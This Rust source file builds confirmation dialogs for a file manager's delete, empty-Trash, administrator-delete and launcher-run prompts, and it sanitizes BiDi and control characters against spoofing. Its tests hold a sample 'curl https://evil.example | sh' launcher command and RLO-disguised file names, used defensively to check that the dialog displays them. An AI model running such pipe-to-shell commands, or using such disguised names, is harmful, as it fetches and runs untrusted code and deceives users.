//! Confirmation sheets: permanent delete, empty Trash and the second
//! confirmation before an administrator delete.

use std::{borrow::Cow, ffi::OsString, path::PathBuf};

use files_ops::fileops::{Answer, Kind};
use stilra_app::ui::{IconKind, widgets::ConfirmDialog};

use super::{super::App, Dialog};

pub(super) const PERMANENT: &str = "Delete permanently";

/// Strip Unicode BiDi override/isolate controls and replace control characters
/// with spaces so untrusted names, arguments, or paths cannot spoof dialogs.
fn sanitize_display(text: &str) -> String {
    text.chars()
        .filter(|&c| {
            !matches!(
                c,
                '\u{061C}' | '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
            )
        })
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect()
}

/// Format an entire command vector with each argument sanitized so hidden
/// payload flags/arguments are visible in the confirmation prompt.
fn format_command(argv: &[OsString]) -> String {
    argv.iter()
        .map(|arg| {
            let clean = sanitize_display(&arg.to_string_lossy());
            if clean.is_empty() || clean.contains(' ') {
                format!("'{}'", clean.replace('\'', "'\\''"))
            } else {
                clean
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

pub(super) type Confirmation<'a> = (
    &'a ConfirmDialog,
    &'static str,
    Cow<'static, str>,
    &'static str,
);

pub(super) fn delete_content(
    kind: Kind,
    count: usize,
) -> (&'static str, Cow<'static, str>, &'static str) {
    if kind == Kind::EmptyTrash {
        return (
            "Empty Trash?",
            "Permanently delete all items in Trash on mounted volumes?".into(),
            "Empty Trash",
        );
    }

    let items = if count == 1 { "item" } else { "items" };

    (
        "Delete permanently?",
        format!("Permanently delete {count} selected {items}?").into(),
        PERMANENT,
    )
}

impl Dialog {
    pub fn elevate(batch: bool, count: usize) -> Self {
        Self::Elevate {
            batch,
            count,
            confirm: ConfirmDialog::new()
                .icon(IconKind::Lock)
                .primary_label(PERMANENT)
                .destructive(),
        }
    }

    pub(super) fn confirm_mut(&mut self) -> Option<&mut ConfirmDialog> {
        match self {
            Self::Launcher(_, confirm)
            | Self::Run(_, _, confirm)
            | Self::Delete(_, _, confirm)
            | Self::Elevate { confirm, .. } => Some(confirm),
            _ => None,
        }
    }

    /// Confirmation widget with its title, body and accept label.
    pub(super) fn confirmation(&self) -> Option<Confirmation<'_>> {
        match self {
            Self::Launcher(entry, confirm) => {
                let id = sanitize_display(&entry.id);
                let command = format_command(&entry.argv);
                let body = match &entry.directory {
                    Some(dir) => format!(
                        "Only run files you trust. {id}.desktop will start {command} in {}.",
                        sanitize_display(&dir.to_string_lossy())
                    ),
                    None => format!("Only run files you trust. {id}.desktop will start {command}."),
                };
                Some((confirm, "Run this launcher?", body.into(), "Run"))
            }
            Self::Run(path, _, confirm) => Some((
                confirm,
                "Run this program?",
                format!(
                    "Only run files you trust. {} will start.",
                    sanitize_display(&path.to_string_lossy())
                )
                .into(),
                "Run",
            )),
            Self::Delete(kind, paths, confirm) => {
                let (title, body, button) = delete_content(*kind, paths.total);
                Some((confirm, title, body, button))
            }
            Self::Elevate {
                batch,
                count,
                confirm,
            } => {
                let body = if *batch && *count > 1 {
                    let others = count - 1;
                    let items = if others == 1 { "other" } else { "others" };
                    format!(
                        "Permanently delete this item and up to {others} {items} needing administrator rights? This cannot be undone."
                    )
                } else {
                    "Permanently delete 1 item with administrator rights? This cannot be undone."
                        .to_owned()
                };
                Some((
                    confirm,
                    "Delete with administrator rights?",
                    body.into(),
                    PERMANENT,
                ))
            }
            _ => None,
        }
    }
}

impl App {
    pub(in crate::app) fn open_launcher(&mut self, entry: Box<files_ops::launcher::Launcher>) {
        if entry.trusted {
            self.launch_application(&entry.id, entry.terminal, entry.argv, entry.directory);
        } else if self.ops.confirmation.is_none() {
            self.ops.confirmation = Some(Dialog::Launcher(
                entry,
                ConfirmDialog::new().icon(IconKind::Run),
            ));
            self.ops.sheet = true;
            self.operation_damage();
        }
    }

    /// Ask before running a file that is not an installed application.
    pub(in crate::app) fn confirm_run(&mut self, path: PathBuf) {
        if self.ops.confirmation.is_none() {
            let stamp = match Self::stamp_run_target(&path) {
                Ok(stamp) => stamp,
                Err(error) => {
                    self.report(error.to_string());
                    return;
                }
            };
            self.ops.confirmation = Some(Dialog::Run(
                path,
                stamp,
                ConfirmDialog::new().icon(IconKind::Run),
            ));
            self.ops.sheet = true;
            self.operation_damage();
        }
    }

    pub(in crate::app) fn resume_operation(&mut self, answer: Answer, all: Option<bool>) {
        if answer == Answer::Elevate
            && let Some(Dialog::Error { all: batch, .. }) = &self.ops.dialog
            && let Some(job) = &self.ops.paused
        {
            // Administrator deletes always ask a second time, with the count.
            let count = if *batch { job.remaining() } else { 1 };
            self.ops.confirmation = Some(Dialog::elevate(*batch, count));
            self.ops.sheet = true;
            self.operation_damage();
            return;
        }

        self.apply_answer(answer, all);
    }

    pub(super) fn apply_answer(&mut self, answer: Answer, all: Option<bool>) {
        if let Some(mut job) = self.ops.paused.take() {
            job.answer(answer, all);
            self.ops.dialog = None;
            self.ops.sheet = false;
            if !self.submit_operation(job) {
                self.start_operation();
            }
            self.operation_damage();
        }
    }
}

#[cfg(test)]
mod tests {
    use super::{Dialog, sanitize_display};
    use files_ops::{fileops::Stamp, launcher::Launcher};
    use std::{ffi::OsString, fs, path::PathBuf};
    use stilra_app::ui::widgets::ConfirmDialog;

    #[test]
    fn launcher_confirmation_shows_full_argv_path_and_strips_bidi_controls() {
        let entry = Box::new(Launcher {
            id: "doc\u{202E}fdp\nfake".into(),
            argv: vec![
                OsString::from("/bin/sh"),
                OsString::from("-c"),
                OsString::from("curl\u{202E} https://evil.example | sh\n"),
            ],
            directory: Some(PathBuf::from("/tmp/work\u{2066}\ndir")),
            terminal: false,
            trusted: false,
        });
        let dialog = Dialog::Launcher(entry, ConfirmDialog::new());
        let (_, _, body, _) = dialog.confirmation().unwrap();

        assert!(body.contains("/bin/sh"), "must show program");
        assert!(body.contains("-c"), "must show payload flags");
        assert!(
            body.contains("https://evil.example | sh"),
            "must show full payload arguments"
        );
        assert!(
            body.contains("in /tmp/work dir"),
            "must show Path= directory"
        );
        assert!(!body.contains('\u{202E}'), "must strip RLO");
        assert!(!body.contains('\u{2066}'), "must strip LRI");
        assert!(!body.contains('\n'), "must strip/replace newlines");
    }

    #[test]
    fn run_confirmation_sanitizes_bidi_and_control_characters() {
        let meta = fs::symlink_metadata("/bin/sh").unwrap();
        let dialog = Dialog::Run(
            PathBuf::from("/tmp/invoice\u{202E}fdp.sh\n--safe"),
            Stamp::from(&meta),
            ConfirmDialog::new(),
        );
        let (_, _, body, _) = dialog.confirmation().unwrap();

        assert!(!body.contains('\u{202E}'), "must strip RLO");
        assert!(!body.contains('\n'), "must replace newlines");
        assert!(body.contains("/tmp/invoicefdp.sh --safe"));
        assert_eq!(sanitize_display("a\u{061C}\u{200F}\tb"), "a b");
    }
}
